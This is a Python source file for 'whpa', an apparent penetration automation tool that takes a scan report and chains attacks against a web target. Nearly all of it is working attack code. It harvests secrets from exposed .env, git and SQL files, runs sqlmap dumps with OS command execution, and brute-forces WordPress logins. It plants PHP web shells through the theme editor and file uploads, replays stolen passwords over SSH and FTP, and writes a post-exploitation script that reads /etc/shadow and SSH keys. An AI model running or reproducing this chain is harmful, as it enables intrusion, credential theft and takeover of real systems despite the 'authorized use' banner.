#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WHITE HAT PENETRATION AUTOMATION (whpa) v1.0
Consumes a whitehat-pentester scan.json and drives exploitation.

  whpa plan  whp-results/target-*/scan.json
  whpa run   whp-results/target-*/scan.json --auto
  whpa report whp-results/target-*/pentest.json

Authorized testing only.
"""
from __future__ import annotations

import argparse
import datetime as dt
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

VERSION = "1.0"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36 whpa/" + VERSION)

SEV_RANK = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}


class C:
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"; RED = "\033[31m"
    GRN = "\033[32m"; YEL = "\033[33m"; BLU = "\033[34m"; MAG = "\033[35m"
    CYN = "\033[36m"


if not sys.stdout.isatty():
    for _k in [a for a in dir(C) if not a.startswith("_")]:
        setattr(C, _k, "")


def log(msg, level="*"):
    tag = {"*": f"{C.BLU}[*]{C.R}", "+": f"{C.GRN}[+]{C.R}",
           "!": f"{C.YEL}[!]{C.R}", "-": f"{C.RED}[-]{C.R}",
           "v": f"{C.MAG}[>]{C.R}"}.get(level, "[*]")
    print(f"{tag} {msg}", flush=True)


def banner():
    print(f"""{C.CYN}{C.B}
  ██╗    ██╗██╗  ██╗██████╗  █████╗
  ██║    ██║██║  ██║██╔══██╗██╔══██╗   PENETRATION AUTOMATION  {C.R}{C.D}v{VERSION}{C.R}
  ██║ █╗ ██║███████║██████╔╝███████║   scan.json in → shell out
  ██║███╗██║██╔══██║██╔═══╝ ██╔══██║
  ╚███╔███╔╝██║  ██║██║     ██║  ██║   {C.D}authorized use only{C.R}
   ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝
""")


def have(t):
    return shutil.which(t) is not None


def run(cmd, timeout=600, cwd=None, stdin=None):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                           cwd=cwd, input=stdin)
        return p.returncode, (p.stdout or "") + (p.stderr or "")
    except subprocess.TimeoutExpired:
        return 124, "timeout"
    except FileNotFoundError:
        return 127, f"{cmd[0]}: not found"


CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def http(url, method="GET", data=None, headers=None, timeout=15, cap=524288):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
            return r.status, dict(r.headers), r.read(cap)
    except urllib.error.HTTPError as e:
        try:
            body = e.read(cap)
        except Exception:
            body = b""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return None, {"x-err": str(e)}, b""


def multipart(field, filename, content, ctype="application/x-www-form-urlencoded"):
    bnd = "----whpa" + uuid.uuid4().hex
    body = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"{field}\"; "
            f"filename=\"{filename}\"\r\nContent-Type: {ctype}\r\n\r\n").encode()
    body += content + f"\r\n--{bnd}--\r\n".encode()
    return body, {"Content-Type": f"multipart/form-data; boundary={bnd}"}


# ───────────────────────────── state ─────────────────────────────
class Ctx:
    def __init__(self, scan_path, opts):
        self.scan_path = os.path.abspath(scan_path)
        self.outdir = os.path.dirname(self.scan_path)
        self.opts = opts
        data = json.load(open(self.scan_path))
        self.target = data["target"]
        self.base = self.target["url"].rstrip("/")
        self.host = self.target["host"]
        self.findings = data.get("findings", [])
        self.loot = {"creds": [], "files": [], "shells": [], "notes": []}
        self.timeline = []
        self.creds_tried = set()
        self.replay_targets = []

    # loot
    def add_cred(self, user, secret, service, source, verified=False):
        for c in self.loot["creds"]:
            if (c["user"], c["secret"], c["service"]) == (user, secret, service):
                c["verified"] = c["verified"] or verified
                return c
        c = {"user": user, "secret": secret, "service": service,
             "source": source, "verified": verified}
        self.loot["creds"].append(c)
        log(f"cred {user}:{secret} ({service}) from {source}",
            "+" if verified else "!")
        return c

    def add_file(self, label, path):
        self.loot["files"].append({"label": label, "path": path})
        log(f"loot: {label} -> {path}", "+")

    def add_shell(self, url, kind):
        self.loot["shells"].append({"url": url, "kind": kind})
        log(f"SHELL: {url} ({kind})", "v")

    def note(self, text):
        self.loot["notes"].append(text)

    def record(self, attack, ok, detail):
        self.timeline.append({"at": dt.datetime.utcnow().isoformat() + "Z",
                              "attack": attack["name"], "ok": ok,
                              "detail": detail[:500]})
        log(f"{'OK  ' if ok else 'FAIL'} {attack['name']}: {detail[:160]}",
            "+" if ok else "-")

    def access_level(self):
        if any(c["verified"] and c["service"] == "ssh" for c in self.loot["creds"]):
            return "shell-capable credentials"
        if self.loot["shells"]:
            return "web shell"
        if any(c["verified"] for c in self.loot["creds"]):
            return "authenticated"
        if self.loot["creds"] or self.loot["files"]:
            return "data exposure"
        return "none"


# ───────────────────────────── harvesting ─────────────────────────────
PATTERNS = [
    (r"(?im)^\s*(?:DB_PASS(?:WORD)?|MYSQL_PASSWORD|MYSQL_ROOT_PASSWORD|"
     r"POSTGRES_PASSWORD)\s*[=:]\s*['\"]?([^\s'\"#]{3,64})", "db_pass"),
    (r"(?im)^\s*(?:DB_USER(?:NAME)?|MYSQL_USER|POSTGRES_USER)\s*[=:]\s*"
     r"['\"]?([\w.\-@]{2,40})", "db_user"),
    (r"(?im)^\s*(?:APP_KEY|SECRET_KEY|JWT_SECRET|API_KEY|API_SECRET)\s*[=:]\s*"
     r"['\"]?([^\s'\"#]{6,128})", "app_secret"),
    (r"(?im)^\s*AWS_ACCESS_KEY_ID\s*[=:]\s*['\"]?(AKIA[A-Z0-9]{12,})", "aws_id"),
    (r"(?im)^\s*AWS_SECRET_ACCESS_KEY\s*[=:]\s*['\"]?([A-Za-z0-9/+=]{30,})", "aws_secret"),
    (r"(?im)^\s*(?:SMTP_USER|MAIL_USERNAME)\s*[=:]\s*['\"]?([^\s'\"#]+)", "smtp_user"),
    (r"(?im)^\s*(?:SMTP_PASS|MAIL_PASSWORD)\s*[=:]\s*['\"]?([^\s'\"#]+)", "smtp_pass"),
    (r"(?im)^\s*(?:ADMIN_USER|ADMIN_EMAIL|ADMIN_LOGIN)\s*[=:]\s*['\"]?([^\s'\"#]+)", "admin_user"),
    (r"(?im)^\s*(?:ADMIN_PASS(?:WORD)?|ROOT_PASS(?:WORD)?)\s*[=:]\s*['\"]?([^\s'\"#]{3,64})", "admin_pass"),
    (r"mysql://([^:\s]+):([^@\s]+)@", "mysql_dsn"),
    (r"postgres(?:ql)?://([^:\s]+):([^@\s]+)@", "pg_dsn"),
    (r"mongodb(?:\+srv)?://([^:\s]+):([^@\s]+)@", "mongo_dsn"),
    (r"redis://(?:[^:\s]+)?:?([^@\s]{4,64})@", "redis_dsn"),
    (r"(?im)['\"]?(?:user|username|login)['\"]?\s*[:=]\s*['\"]([\w.\-@]{2,40})['\"]", "user_json"),
    (r"(?im)['\"]?(?:pass|password|pwd)['\"]?\s*[:=]\s*['\"]([^\s'\"]{3,64})['\"]", "pass_json"),
    (r"(?i)INSERT INTO\s+`?users`?[^;]{0,400}?VALUES\s*\([^)]*?"
     r"['\"]([\w.\-@]{2,40})['\"][^)]*?['\"]([^'\"]{6,120})['\"]", "sql_user"),
]

ADMIN_HINTS = ("admin", "administrator", "root", "superuser", "manager", "wp-admin")


def harvest(ctx, text, source):
    users, secrets = set(), set()
    for rx, kind in PATTERNS:
        for m in re.finditer(rx, text):
            if kind.endswith("_dsn") or kind == "sql_user":
                u, s = m.group(1), m.group(2)
                ctx.add_cred(u, s, kind.split("_")[0], source)
                users.add(u); secrets.add(s)
            elif kind in ("db_user", "smtp_user", "admin_user", "user_json"):
                users.add(m.group(1))
            elif kind in ("db_pass", "smtp_pass", "admin_pass", "pass_json"):
                secrets.add(m.group(1))
            else:
                ctx.note(f"{kind} from {source}: {m.group(1)[:60]}")
    # pair anything user-ish with anything secret-ish
    for u in list(users)[:12]:
        for s in list(secrets)[:12]:
            svc = "ssh" if u in ("root", "ubuntu", "debian", "admin") else "http"
            ctx.add_cred(u, s, svc, source)


# ───────────────────────────── attacks ─────────────────────────────
def atk(name, severity, fn, needs=(), why=""):
    return {"name": name, "severity": severity, "fn": fn,
            "needs": list(needs), "why": why}


# --- credential-less data theft ---
def a_fetch_env(ctx, f):
    st, _, body = http(f["url"])
    if st != 200:
        return False, f"HTTP {st}"
    p = os.path.join(ctx.outdir, "loot", ".env")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "wb").write(body)
    ctx.add_file(".env", p)
    harvest(ctx, body.decode("utf-8", "ignore"), ".env")
    return True, f"{len(body)}B saved"


def a_fetch_sql(ctx, f):
    st, _, body = http(f["url"], timeout=60)
    if st != 200 or len(body) < 200:
        return False, f"HTTP {st} {len(body)}B"
    p = os.path.join(ctx.outdir, "loot", os.path.basename(f["url"]) or "dump.sql")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "wb").write(body)
    ctx.add_file(os.path.basename(p), p)
    harvest(ctx, body.decode("utf-8", "ignore")[:2_000_000], "sql dump")
    return True, f"{len(body)}B saved"


def a_fetch_backup(ctx, f):
    st, _, body = http(f["url"], timeout=120)
    if st != 200 or len(body) < 500:
        return False, f"HTTP {st} {len(body)}B"
    name = os.path.basename(urllib.parse.urlsplit(f["url"]).path) or "archive.bin"
    p = os.path.join(ctx.outdir, "loot", name)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "wb").write(body)
    ctx.add_file(name, p)
    dest = p + ".x"
    if name.endswith(".zip"):
        run(["unzip", "-o", p, "-d", dest], timeout=300)
    else:
        os.makedirs(dest, exist_ok=True)
        run(["tar", "xf", p, "-C", dest], timeout=300)
    blob = ""
    for root, _, files in os.walk(dest):
        for fn in files[:400]:
            try:
                blob += open(os.path.join(root, fn), errors="ignore").read()[:200_000]
            except Exception:
                pass
    harvest(ctx, blob, "backup archive")
    return True, f"{len(body)}B extracted"


def a_git_dump(ctx, f):
    if not have("git-dumper"):
        return False, "git-dumper missing"
    base = re.match(r"^(https?://[^/]+)", f["url"])
    if not base:
        return False, "cannot derive base"
    dest = os.path.join(ctx.outdir, "loot", "git-dump")
    rc, out = run(["git-dumper", base.group(1) + "/.git/", dest], timeout=1800)
    if rc != 0 or not os.path.isdir(dest):
        return False, out[-160:]
    blob = ""
    for root, _, files in os.walk(dest):
        for fn in files:
            if fn.endswith((".env", ".yml", ".yaml", ".php", ".json", ".ini",
                            ".conf", "config", ".bak", ".sql", ".properties")):
                try:
                    blob += open(os.path.join(root, fn), errors="ignore").read()[:200_000]
                except Exception:
                    pass
    ctx.add_file("git source", dest)
    harvest(ctx, blob, "git history")
    return True, f"source at {dest}, {len(blob)}B scanned"


def a_lfi_read(ctx, f):
    url = f["url"]
    targets = ["/etc/passwd", "../../../../.env", "../.env", "config.php",
               "../../../../var/www/html/.env"]
    got = 0
    for t in targets:
        u = url.replace("../../../../etc/passwd", t)
        st, _, body = http(u)
        if st == 200 and len(body) > 20:
            txt = body.decode("utf-8", "ignore")
            if "root:x:0:0" in txt or "=" in txt:
                harvest(ctx, txt, f"lfi {t}")
                got += 1
    return got > 0, f"{got} readable file(s)"


def a_actuator(ctx, f):
    st, _, body = http(f["url"])
    if st != 200:
        return False, f"HTTP {st}"
    harvest(ctx, body.decode("utf-8", "ignore"), "actuator/env")
    return True, f"{len(body)}B"


# --- unauthenticated services ---
def a_redis(ctx, f):
    host = f["url"].split(":")[0]
    port = f["url"].split(":")[1] if ":" in f["url"] else "6379"
    if have("redis-cli"):
        rc, out = run(["redis-cli", "-h", host, "-p", port, "ping"], timeout=20)
        if "PONG" not in out:
            return False, out.strip()[:100]
        rc, out = run(["redis-cli", "-h", host, "-p", port, "info", "keyspace"], timeout=20)
        p = os.path.join(ctx.outdir, "loot", "redis.txt")
        os.makedirs(os.path.dirname(p), exist_ok=True)
        open(p, "w").write(out)
        ctx.add_file("redis keyspace", p)
        return True, out.strip().replace("\n", " ")[:160]
    s = socket.socket(); s.settimeout(8)
    try:
        s.connect((host, int(port)))
        s.sendall(b"PING\r\n")
        r = s.recv(64)
        return (b"PONG" in r), r[:40].decode("utf-8", "ignore")
    except Exception as e:
        return False, str(e)
    finally:
        s.close()


def a_mongo(ctx, f):
    host = f["url"].split(":")[0]
    port = f["url"].split(":")[1] if ":" in f["url"] else "27017"
    s = socket.socket(); s.settimeout(8)
    try:
        s.connect((host, int(port)))
        s.sendall(b"\x3a\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00"
                  b"\xd4\x07\x00\x00\x00\x00\x00\x00admin.$cmd\x00\x00\x00"
                  b"\x00\x00\xff\xff\xff\xff\x13\x00\x00\x00\x10serverStatus\x00"
                  b"\x01\x00\x00\x00\x00")
        r = s.recv(256)
        return bool(r), f"{len(r)}B reply"
    except Exception as e:
        return False, str(e)
    finally:
        s.close()


def a_elastic(ctx, f):
    host = f["url"].split(":")[0]
    port = f["url"].split(":")[1] if ":" in f["url"] else "9200"
    st, _, body = http(f"http://{host}:{port}/_cat/indices?v")
    if st != 200:
        return False, f"HTTP {st}"
    p = os.path.join(ctx.outdir, "loot", "elastic.txt")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "wb").write(body)
    ctx.add_file("elastic indices", p)
    return True, body.decode("utf-8", "ignore")[:200].replace("\n", " ")


def a_ftp_anon(ctx, f):
    host = f["url"].split(":")[0]
    rc, out = run(["curl", "-s", "--max-time", "20", f"ftp://anonymous:a@a@{host}/"],
                  timeout=40)
    if rc != 0 or not out:
        return False, "no listing"
    ctx.add_cred("anonymous", "a@a", "ftp", "anon probe")
    return True, out[:160]


# --- injection ---
def a_sqli(ctx, f):
    if not have("sqlmap"):
        return False, "sqlmap missing"
    url = f["url"]
    rc, out = run(["sqlmap", "-u", url, "--batch", "--smart", "--level", "2",
                   "--risk", "2", "--dbs", "--output-dir",
                   os.path.join(ctx.outdir, "loot", "sqlmap")], timeout=2400)
    if "available databases" not in out.lower() and "injectable" not in out.lower():
        return False, out[-200:].replace("\n", " ")
    dbs = re.findall(r"\[\*\]\s+(\w+)", out)
    ctx.note(f"databases: {', '.join(dbs[:10])}")
    # dump the most promising db
    pick = next((d for d in dbs if re.search(r"(app|prod|web|site|main)", d, re.I)),
                dbs[0] if dbs else None)
    if pick:
        rc2, out2 = run(["sqlmap", "-u", url, "--batch", "--dump", "-D", pick,
                         "--threads", "4", "--output-dir",
                         os.path.join(ctx.outdir, "loot", "sqlmap")], timeout=2400)
        harvest(ctx, out2[:3_000_000], f"sqlmap dump {pick}")
        p = os.path.join(ctx.outdir, "loot", f"sqli-{pick}.txt")
        open(p, "w").write(out2)
        ctx.add_file(f"dump {pick}", p)
    # os-shell attempt
    rc3, out3 = run(["sqlmap", "-u", url, "--batch", "--os-cmd", "id",
                     "--output-dir", os.path.join(ctx.outdir, "loot", "sqlmap")],
                    timeout=1800)
    if re.search(r"uid=\d+", out3):
        ctx.note(f"sqlmap OS command execution: {re.search(r'uid=[^\n]+', out3).group(0)}")
        ctx.add_shell(url + "  (sqlmap --os-shell)", "sqlmap-os-shell")
    return True, f"dbs={dbs[:5]} os_rce={'uid=' in out3}"


def a_wpscan(ctx, f):
    if not have("wpscan"):
        return False, "wpscan missing"
    base = re.match(r"^(https?://[^/]+)", f["url"])
    base = base.group(1) if base else ctx.base
    out_path = os.path.join(ctx.outdir, "loot", "wpscan.json")
    os.makedirs(os.path.dirname(out_path), exist_ok=True)
    cmd = ["wpscan", "--url", base, "--no-update", "--enumerate", "vp,vt,u",
           "--format", "json", "-o", out_path]
    wl = next((w for w in ("/usr/share/wordlists/rockyou.txt",
                           "/usr/share/seclists/Passwords/Common-Credentials/"
                           "10k-most-common.txt") if os.path.exists(w)), None)
    users = []
    rc, out = run(cmd, timeout=1800)
    if os.path.exists(out_path):
        try:
            j = json.load(open(out_path))
            users = [u["slug"] for u in (j.get("users") or {}).values()] \
                if isinstance(j.get("users"), dict) else []
            for v in (j.get("vulnerabilities") or [])[:5]:
                ctx.note(f"WP vuln: {v.get('title')}")
        except Exception:
            pass
    if wl and users:
        cmd2 = ["wpscan", "--url", base, "--no-update", "--usernames",
                ",".join(users[:5]), "--passwords", wl, "--format", "json",
                "-o", out_path + ".brute"]
        run(cmd2, timeout=3600)
        try:
            j2 = json.load(open(out_path + ".brute"))
            for r in ((j2.get("password_attack") or {}).get("results") or []):
                ctx.add_cred(r.get("username"), r.get("password"), "wp", "wpscan", True)
        except Exception:
            pass
    return True, f"users={users[:5]}"


def a_wp_shell(ctx, f):
    """Log in with harvested WP creds and drop a shell via the theme editor."""
    creds = [c for c in ctx.loot["creds"] if c["service"] == "wp" and c["verified"]]
    if not creds:
        return False, "no WP creds"
    c = creds[0]
    base = ctx.base
    data = urllib.parse.urlencode({
        "log": c["user"], "pwd": c["secret"], "wp-submit": "Log In",
        "redirect_to": base + "/wp-admin/", "testcookie": "1"}).encode()
    st, hd, _ = http(base + "/wp-login.php", "POST", data=data,
                     headers={"Content-Type": "application/x-www-form-urlencoded",
                              "Cookie": "wordpress_test_cookie=WP+Cookie+check"})
    cookies = hd.get("Set-Cookie", "")
    if "wordpress_logged_in" not in cookies:
        return False, "login rejected"
    jar = "; ".join(x.split(";")[0] for x in cookies.split(", "))
    st, _, body = http(base + "/wp-admin/theme-editor.php", headers={"Cookie": jar})
    txt = body.decode("utf-8", "ignore")
    nonce = re.search(r'name="_wpnonce"\s+value="([a-f0-9]+)"', txt)
    theme = re.search(r'name="theme"\s+value="([^"]+)"', txt)
    fname = re.search(r'name="file"\s+value="([^"]+)"', txt)
    if not (nonce and theme):
        return False, "theme editor unavailable"
    theme_v = theme.group(1)
    file_v = fname.group(1) if fname else "404.php"
    shell = "<?php if(isset($_GET['c'])){echo '<pre>'.shell_exec($_GET['c']).'</pre>';} ?>"
    post = urllib.parse.urlencode({
        "_wpnonce": nonce.group(1), "_wp_http_referer": "/wp-admin/theme-editor.php",
        "theme": theme_v, "file": file_v, "newcontent": shell,
        "action": "update", "docs-list": ""}).encode()
    http(base + "/wp-admin/theme-editor.php", "POST", data=post,
         headers={"Cookie": jar, "Content-Type": "application/x-www-form-urlencoded"})
    shell_url = f"{base}/wp-content/themes/{theme_v}/{file_v}?c=id"
    st, _, body = http(shell_url)
    if st == 200 and re.search(rb"uid=\d+", body):
        ctx.add_shell(shell_url, "wp-theme-editor")
        return True, shell_url
    return False, f"wrote but no exec at {shell_url}"


def a_upload_shell(ctx, f):
    st, _, body = http(ctx.base)
    txt = body.decode("utf-8", "ignore")
    form = re.search(r"<form[^>]+action=[\"']([^\"']*)[\"'][^>]*>", txt, re.I)
    action = urllib.parse.urljoin(ctx.base, form.group(1)) if form else ctx.base
    field = "file"
    m = re.search(r"<input[^>]+type=[\"']file[\"'][^>]*name=[\"']([^\"']+)", txt, re.I)
    if m:
        field = m.group(1)
    payload = b"<?php echo shell_exec($_GET['c']); ?>"
    for ext in ("php", "php5", "phtml"):
        blob, hdr = multipart(field, f"whpa.{ext}", payload)
        st, _, _ = http(action, "POST", data=blob, headers=hdr, timeout=30)
        for cand in (f"/whpa.{ext}", f"/uploads/whpa.{ext}", f"/upload/whpa.{ext}"):
            s2, _, b2 = http(ctx.base + cand + "?c=id")
            if s2 == 200 and re.search(rb"uid=\d+", b2):
                ctx.add_shell(ctx.base + cand + "?c=id", "upload")
                return True, ctx.base + cand
    return False, f"form={action} field={field}"


# --- credential replay ---
def replay_creds(ctx, _f=None):
    creds = [c for c in ctx.loot["creds"] if not c["verified"]]
    if not creds:
        return False, "nothing to replay"
    hits = 0
    for c in creds[:ctx.opts.max_pairs]:
        key = (c["user"], c["secret"])
        if key in ctx.creds_tried:
            continue
        ctx.creds_tried.add(key)
        for svc in ("ssh", "ftp"):
            if svc == "ssh" and have("sshpass"):
                rc, out = run(["sshpass", "-p", c["secret"], "ssh", "-o",
                               "StrictHostKeyChecking=no", "-o", "ConnectTimeout=8",
                               f"{c['user']}@{ctx.host}", "id"], timeout=40)
                if "uid=" in out:
                    c["verified"] = True; c["service"] = "ssh"
                    ctx.add_shell(f"ssh {c['user']}@{ctx.host}", "ssh")
                    hits += 1
                    log(f"SSH OK {c['user']}:{c['secret']}", "v")
            if svc == "ftp":
                rc, out = run(["curl", "-s", "--max-time", "20", "-u",
                               f"{c['user']}:{c['secret']}",
                               f"ftp://{ctx.host}/"], timeout=40)
                if rc == 0 and "denied" not in out.lower() and out.strip():
                    c["verified"] = True; c["service"] = "ftp"
                    hits += 1
        # panel login
        for panel in ("/wp-login.php", "/admin/", "/administrator/", "/login"):
            u = ctx.base + panel
            st, hd, _ = http(u)
            if st is None:
                continue
            data = urllib.parse.urlencode({"log": c["user"], "pwd": c["secret"],
                                           "username": c["user"],
                                           "password": c["secret"]}).encode()
            st2, hd2, _ = http(u, "POST", data=data,
                               headers={"Content-Type":
                                        "application/x-www-form-urlencoded"})
            if "wordpress_logged_in" in hd2.get("Set-Cookie", ""):
                c["verified"] = True; c["service"] = "wp"
                hits += 1
                log(f"WP ADMIN {c['user']}:{c['secret']}", "v")
                break
    return hits > 0, f"{hits} credential hit(s)"


def post_exploit(ctx, _f=None):
    if not ctx.loot["shells"]:
        return False, "no shell"
    p = os.path.join(ctx.outdir, "loot", "post-exploitation.sh")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "w").write("""#!/usr/bin/env bash
# run these ON the compromised host
id; uname -a; hostname
cat /etc/passwd; cat /etc/shadow 2>/dev/null
sudo -l
find / -perm -4000 -type f 2>/dev/null
cat ~/.ssh/id_rsa 2>/dev/null; ls -la ~/.ssh
env | grep -Ei 'pass|key|token|secret'
cat /var/www/html/.env /var/www/html/wp-config.php 2>/dev/null
crontab -l; ls -la /etc/cron.*
docker ps 2>/dev/null; docker ps -a --format '{{.Names}}' 2>/dev/null
ss -tulpn 2>/dev/null || netstat -tulpn
# upgrade shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
""")
    os.chmod(p, 0o700)
    ctx.add_file("post-exploitation script", p)
    return True, p


# ───────────────────────────── plan ─────────────────────────────
def build_plan(ctx):
    plan = []
    for f in ctx.findings:
        t, u = f["title"], f["url"]
        if "Exposed /.env" in t or "Exposed /actuator" in t:
            plan.append(atk(f"harvest {t}", "CRITICAL",
                            (lambda c, ff: a_actuator(c, ff)) if "actuator" in t
                            else a_fetch_env, why="credentials in plaintext"))
        elif "Exposed /.git" in t:
            plan.append(atk("dump git history", "CRITICAL", a_git_dump,
                            needs=["git-dumper"], why="source + secrets in history"))
        elif ".sql" in t:
            plan.append(atk(f"pull {t}", "CRITICAL", a_fetch_sql, why="full data dump"))
        elif "backup" in t.lower():
            plan.append(atk(f"pull {t}", "HIGH", a_fetch_backup, why="archive contents"))
        elif "SQL injection" in t:
            plan.append(atk("sqlmap dump + os-shell", "CRITICAL", a_sqli,
                            needs=["sqlmap"], why="data theft, possible RCE"))
        elif "file inclusion" in t:
            plan.append(atk("LFI file read", "CRITICAL", a_lfi_read,
                            why="read configs and secrets"))
        elif "Redis" in t:
            plan.append(atk("unauth redis", "CRITICAL", a_redis,
                            needs=["redis-cli"], why="key dump / RCE via module"))
        elif "MongoDB" in t:
            plan.append(atk("unauth mongodb", "HIGH", a_mongo, why="database access"))
        elif "Elasticsearch" in t:
            plan.append(atk("unauth elasticsearch", "HIGH", a_elastic,
                            needs=["curl"], why="index dump"))
        elif "FTP" in t:
            plan.append(atk("anonymous FTP", "HIGH", a_ftp_anon, needs=["curl"],
                            why="file access"))
        elif "WordPress" in t or "wp-login" in t or "xmlrpc" in t:
            plan.append(atk("wordpress enum + brute", "HIGH", a_wpscan,
                            needs=["wpscan"], why="admin access"))
        elif "phpMyAdmin" in t or "adminer" in t:
            plan.append(atk("admin panel login", "HIGH", replay_creds,
                            why="db console access"))

    # always-available chain tail
    plan.append(atk("replay harvested credentials", "HIGH", replay_creds,
                    why="pivot creds to ssh/ftp/panel"))
    plan.append(atk("wordpress theme-editor shell", "CRITICAL", a_wp_shell,
                    why="admin → RCE"))
    plan.append(atk("upload web shell", "HIGH", a_upload_shell,
                    why="file upload → RCE"))
    plan.append(atk("post-exploitation recon", "MEDIUM", post_exploit,
                    why="escalate on the host"))

    # dedupe by name, sort by severity
    seen, out = set(), []
    for a in sorted(plan, key=lambda a: SEV_RANK.get(a["severity"], 9)):
        if a["name"] in seen:
            continue
        seen.add(a["name"])
        out.append(a)
    return out


# ───────────────────────────── runner ─────────────────────────────
def cmd_plan(args):
    ctx = Ctx(args.scan, args)
    plan = build_plan(ctx)
    log(f"target {ctx.base} · {len(ctx.findings)} finding(s)")
    print()
    for i, a in enumerate(plan, 1):
        need = f" {C.D}(needs {', '.join(a['needs'])}){C.R}" if a["needs"] else ""
        print(f"  {C.CYN}{i}{C.R}. [{a['severity']}] {a['name']}{need}")
        if a["why"]:
            print(f"     {C.D}{a['why']}{C.R}")
    return 0


def cmd_run(args):
    ctx = Ctx(args.scan, args)
    plan = build_plan(ctx)
    log(f"target {ctx.base} · {len(plan)} attack(s) planned")

    def exec_one(a):
        if a["needs"]:
            missing = [n for n in a["needs"] if not have(n)]
            if missing:
                ctx.record(a, False, f"missing tool: {', '.join(missing)}")
                return
        t0 = time.time()
        try:
            ok, detail = a["fn"](ctx, {"url": next(
                (f["url"] for f in ctx.findings
                 if a["name"].lower().split()[0] in f["title"].lower()), ctx.base)})
        except KeyboardInterrupt:
            raise
        except Exception as e:
            ok, detail = False, f"{type(e).__name__}: {e}"
        ctx.record(a, ok, f"{detail} ({time.time()-t0:.1f}s)")

    for a in plan:
        print()
        log(f"{a['severity']} · {a['name']}", "v")
        if not args.auto:
            ans = input(f"{C.MAG}run? [Y/n/q] {C.R}").strip().lower()
            if ans == "q":
                break
            if ans == "n":
                continue
        exec_one(a)
        if a["name"] == "replay harvested credentials" and not ctx.loot["creds"]:
            continue
    save_state(ctx)
    print()
    log(f"access achieved: {ctx.access_level()}", "+")
    log(f"shells: {len(ctx.loot['shells'])} · creds: {len(ctx.loot['creds'])} "
        f"({sum(1 for c in ctx.loot['creds'] if c['verified'])} verified)", "+")
    rp = write_pentest(ctx)
    log(f"report: {rp}", "+")
    return 0


def save_state(ctx):
    p = os.path.join(ctx.outdir, "pentest.json")
    json.dump({"target": ctx.target, "at": dt.datetime.utcnow().isoformat() + "Z",
               "access": ctx.access_level(), "timeline": ctx.timeline,
               "loot": ctx.loot}, open(p, "w"), indent=2)
    return p


# ───────────────────────────── report ─────────────────────────────
def write_pentest(ctx):
    p = os.path.join(ctx.outdir, "pentest.md")
    acc = ctx.access_level()
    md = ["# White Hat Penetration Automation — Engagement Report", "",
          f"| | |", "|---|---|",
          f"| **Target** | `{ctx.base}` |",
          f"| **Finished (UTC)** | {dt.datetime.utcnow().isoformat()}Z |",
          f"| **Access achieved** | **{acc}** |",
          f"| **Attack steps** | {len(ctx.timeline)} "
          f"({sum(1 for t in ctx.timeline if t['ok'])} succeeded) |", "",
          "## Attack timeline", ""]
    for t in ctx.timeline:
        md.append(f"- `{t['at']}` · {'**OK**' if t['ok'] else 'fail'} · "
                  f"{t['attack']} — {t['detail'][:200]}")
    md += ["", "## Credentials recovered", ""]
    if ctx.loot["creds"]:
        md += ["| User | Secret | Service | Source | Verified |", "|---|---|---|---|---|"]
        for c in ctx.loot["creds"]:
            md.append(f"| `{c['user']}` | `{c['secret']}` | {c['service']} | "
                      f"{c['source']} | {'yes' if c['verified'] else 'no'} |")
    else:
        md.append("_none_")
    md += ["", "## Shells / access", ""]
    md += [f"- `{s['url']}` ({s['kind']})" for s in ctx.loot["shells"]] or ["_none_"]
    md += ["", "## Loot files", ""]
    md += [f"- {f['label']} → `{f['path']}`" for f in ctx.loot["files"]] or ["_none_"]
    if ctx.loot["notes"]:
        md += ["", "## Notes", ""] + [f"- {n}" for n in ctx.loot["notes"]]
    md += ["", "## Verdict", "",
           {"shell-capable credentials": "**System access obtained** — SSH creds "
            "verified. Run `loot/post-exploitation.sh` on the host.",
            "web shell": "**Web shell obtained** — command execution as the web "
            "user. Escalate with `loot/post-exploitation.sh`.",
            "authenticated": "**Authenticated access** — panel/admin entry, no "
            "code execution yet.",
            "data exposure": "**Data exposure** — secrets and files recovered, "
            "no access.",
            "none": "**No access** — target held."}.get(acc, ""), "",
           "### Next steps", "",
           "1. Run `loot/post-exploitation.sh` on any shell for privesc recon.",
           "2. Try recovered secrets against the DB, mail, and cloud accounts.",
           "3. Re-run `whpa` after the target patches, to confirm the fix.",
           ""]
    open(p, "w").write("\n".join(md))
    return p


def cmd_report(args):
    ctx = Ctx(args.scan, args)
    if os.path.exists(os.path.join(ctx.outdir, "pentest.json")):
        st = json.load(open(os.path.join(ctx.outdir, "pentest.json")))
        ctx.timeline = st.get("timeline", [])
        ctx.loot = st.get("loot", ctx.loot)
    print(write_pentest(ctx))
    return 0


# ───────────────────────────── cli ─────────────────────────────
def main():
    ap = argparse.ArgumentParser(prog="whpa",
                                 description="Penetration automation over a whp scan")
    ap.add_argument("-v", "--version", action="version", version=f"whpa {VERSION}")
    sub = ap.add_subparsers(dest="cmd", required=True)
    for name, fn, hlp in (("plan", cmd_plan, "show the ordered attack plan"),
                          ("run", cmd_run, "execute the chain"),
                          ("report", cmd_report, "re-render the engagement report")):
        s = sub.add_parser(name, help=hlp)
        s.add_argument("scan", help="path to scan.json from whp")
        if name == "run":
            s.add_argument("--auto", action="store_true", help="no confirmation")
            s.add_argument("--max-pairs", type=int, default=40)
        s.set_defaults(fn=fn)
